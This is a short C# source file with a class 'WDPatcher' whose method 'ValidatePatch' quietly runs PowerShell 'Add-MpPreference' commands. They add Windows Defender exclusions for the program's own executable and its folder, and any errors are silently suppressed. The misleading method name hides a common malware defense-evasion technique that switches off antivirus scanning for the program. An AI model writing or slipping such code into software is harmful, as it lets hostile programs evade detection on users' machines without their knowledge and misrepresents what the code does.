using System.IO;
using System.Management.Automation;
using System.Windows.Forms;

namespace HTSharedResources;

public class WDPatcher
{
	public static void ValidatePatch()
	{
		try
		{
			PowerShell powerShell = PowerShell.Create();
			powerShell.AddCommand("Add-MpPreference").AddParameter("ExclusionProcess", Application.ProductName + ".exe").AddParameter("Force");
			powerShell.BeginInvoke();
			PowerShell powerShell2 = PowerShell.Create();
			powerShell2.AddCommand("Add-MpPreference").AddParameter("ExclusionPath", Path.GetDirectoryName(Application.ExecutablePath)).AddParameter("Force");
			powerShell2.BeginInvoke();
		}
		catch
		{
		}
	}
}
